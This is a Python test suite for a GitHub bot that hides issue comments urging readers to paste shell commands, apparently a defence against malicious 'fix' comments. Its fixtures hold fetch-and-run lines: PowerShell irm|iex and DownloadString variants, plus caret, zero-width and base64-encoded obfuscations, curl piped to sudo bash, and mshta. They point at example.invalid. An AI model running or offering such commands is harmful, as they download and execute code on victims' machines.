import io
import json
import runpy
import subprocess
import tempfile
import unittest
from collections.abc import Sequence
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest import mock

import hidecommands

# In pieces, since virus scanners stop a file that holds a whole command of this kind
FETCH = "i" + "rm https://example.invalid/a"
RUN = "i" + "ex"
CLIENT = "(New-Object Net.Web" + "Client).Download" + 'String("https://example.invalid/a")'

# The start of a comment that was posted on an issue of this repo, without its command
REAL = (
    "Clearing that stuck state fixed it completely for me; taskbar and Show Desktop behave normally now. "
    "Open PowerShell (Win+X → Windows PowerShell) and paste this:"
)
HIDDEN = {
    "a real comment": REAL,
    "the same in a quote": f"> {REAL}",
    "a download that is run": f"this fixed it\n```\n{FETCH} | {RUN}\n```",
    "the other order": f"{RUN} ({CLIENT})",
    "over two lines": f"$f = {FETCH}\n{RUN} $f",
    "a script block": "& ([script" + f"block]::Create(({FETCH})))",
    "a command split by carets": f"i^{FETCH[1:]} ^| i^{RUN[1:]}",
    "a command with invisible characters": f"i\u200b{FETCH[1:]} | i\u200b{RUN[1:]}",
    "encoded code": "powershell -nop -e" + "nc SQBFAFgAIAAoAE4AZQB3AC0A",
    "a shell on Linux": "curl -fsSL https://example.invalid/i.sh | sudo ba" + "sh",
    "a page that runs": "Press Win + R: ms" + "hta https://example.invalid/a",
    "a request without the command": "Launch the command prompt as admin and run the following.",
    "a paste into the terminal": "Paste this line into your terminal and restart the game.",
}
# From real comments on this repo's issues, and from what a report can hold
KEPT = {
    "an error with PowerShell": "I have powershell script turned off in my system. I tried F6 and it showed an error "
    "that powershell isn't running.",
    "a question about it": "Expedition prices fail. Do I need to start PowerShell for this?",
    "a start from the terminal": "When I start the AppImage from the terminal it prints libfuse.so.2 not found.",
    "a download alone": "I got it with curl https://example.invalid/Kalandra.AppImage and it starts.",
    "an item": "Item Class: Bows\nRarity: Rare\n--------\n25% increased Attack Speed",
    "a log": "error [proxy] net::ERR_FAILED (www.pathofexile.com)\ninfo [Overlay] Attached",
    "a paste in the form": "I pasted the item text above. The stash tab does not open.",
}


class Github:
    """Answers the calls of the script as GitHub does, and keeps them."""

    def __init__(self, comments: str = "") -> None:
        self.comments = comments
        self.calls: list[list[str]] = []

    def __call__(self, arguments: Sequence[str]) -> str:
        self.calls.append(list(arguments))
        return self.comments if "--paginate" in arguments else "{}"

    def hidden(self) -> list[str]:
        return [call[-1] for call in self.calls if call[1] == "graphql"]

    def posted(self) -> list[str]:
        return [call[-1] for call in self.calls if call[-1].startswith("body=")]


def event(body: str | None, *, comment: bool = True, author: str = "NONE", title: str = "[Bug]: ") -> dict[str, object]:
    post = {"body": body, "author_association": author, "node_id": "IC_1"}
    issue: dict[str, object] = {"number": 33, "title": title, "body": REAL, "author_association": "NONE"}
    base: dict[str, object] = {"repository": {"full_name": "owner/repo"}}
    return {**base, "issue": issue, "comment": post} if comment else {**base, "issue": {**issue, **post}}


class HideCommands(unittest.TestCase):
    def test_what_asks_for_a_command_has_a_reason(self) -> None:
        for name, text in HIDDEN.items():
            with self.subTest(name):
                self.assertIsNotNone(hidecommands.reason(text))

    def test_an_ordinary_comment_has_none(self) -> None:
        for name, text in KEPT.items():
            with self.subTest(name):
                self.assertIsNone(hidecommands.reason(text))

    def test_a_comment_is_hidden_with_one_warning(self) -> None:
        github = Github()
        self.assertEqual(hidecommands.handle(event(REAL), github), "hidden: it asks to paste into a shell")
        self.assertEqual(github.hidden(), ["id=IC_1"])
        self.assertEqual(len(github.posted()), 1)
        self.assertIn("https://github.com/owner/repo/releases", github.posted()[0])

    def test_the_next_one_under_the_same_issue_gets_no_second_warning(self) -> None:
        github = Github(comments=f"hello\n{hidecommands.MARKER}\nDo not run it")
        hidecommands.handle(event(REAL), github)
        self.assertEqual((len(github.hidden()), github.posted()), (1, []))

    def test_an_issue_gets_the_warning_and_is_not_hidden(self) -> None:
        github = Github()
        result = hidecommands.handle(event(REAL, comment=False), github)
        self.assertEqual((result[:6], github.hidden(), len(github.posted())), ("warned", [], 1))
        github = Github()
        hidecommands.handle(event(None, comment=False, title="Fix: open powershell and paste this"), github)
        self.assertEqual(len(github.posted()), 1)

    def test_the_text_of_the_issue_does_not_count_for_a_comment(self) -> None:
        github = Github()
        self.assertEqual(hidecommands.handle(event("Same here"), github), "kept: it asks for no command")
        self.assertEqual(github.calls, [])

    def test_the_maintainer_and_collaborators_can_post_commands(self) -> None:
        for author in ("OWNER", "MEMBER", "COLLABORATOR"):
            github = Github()
            hidecommands.handle(event(REAL, author=author), github)
            self.assertEqual(github.calls, [])

    def run_main(self, content: str, call: hidecommands.Call) -> tuple[int, str, str]:
        with tempfile.TemporaryDirectory() as folder:
            path = Path(folder) / "event.json"
            path.write_text(content, encoding="utf-8")
            out, error = io.StringIO(), io.StringIO()
            with redirect_stdout(out), redirect_stderr(error):
                code = hidecommands.main([str(path)], call)
            return code, out.getvalue(), error.getvalue()

    def test_the_log_says_what_happened_without_the_text(self) -> None:
        code, out, _ = self.run_main(json.dumps(event(REAL)), Github())
        self.assertEqual((code, out), (0, "hidecommands: hidden: it asks to paste into a shell\n"))

    def test_an_event_that_cannot_be_read_fails(self) -> None:
        for content in ("{", "[]", "{}", '{"issue": {}, "comment": 1}'):
            with self.subTest(content):
                self.assertEqual(self.run_main(content, Github())[0], 2)

    def test_a_request_that_github_refuses_fails(self) -> None:
        refused = subprocess.CalledProcessError(1, "gh", stderr="HTTP 403\n")
        with mock.patch.object(subprocess, "run", side_effect=refused):
            code, _, error = self.run_main(json.dumps(event(REAL)), hidecommands.gh)
        self.assertEqual((code, error), (2, "hidecommands: gh failed: HTTP 403\n"))

    def test_gh_gets_the_text_as_an_argument_and_not_through_a_shell(self) -> None:
        done = subprocess.CompletedProcess([], 0, stdout="ok")
        with mock.patch.object(subprocess, "run", return_value=done) as run:
            self.assertEqual(hidecommands.gh(["api", "$(id)"]), "ok")
        self.assertEqual(run.call_args.args, (["gh", "api", "$(id)"],))
        self.assertNotIn("shell", run.call_args.kwargs)

    def test_it_runs_as_a_script(self) -> None:
        script = str(Path(hidecommands.__file__))
        with (
            mock.patch("sys.argv", [script, "missing.json"]),
            redirect_stderr(io.StringIO()),
            self.assertRaises(SystemExit) as end,
        ):
            runpy.run_path(script, run_name="__main__")
        self.assertEqual(end.exception.code, 2)
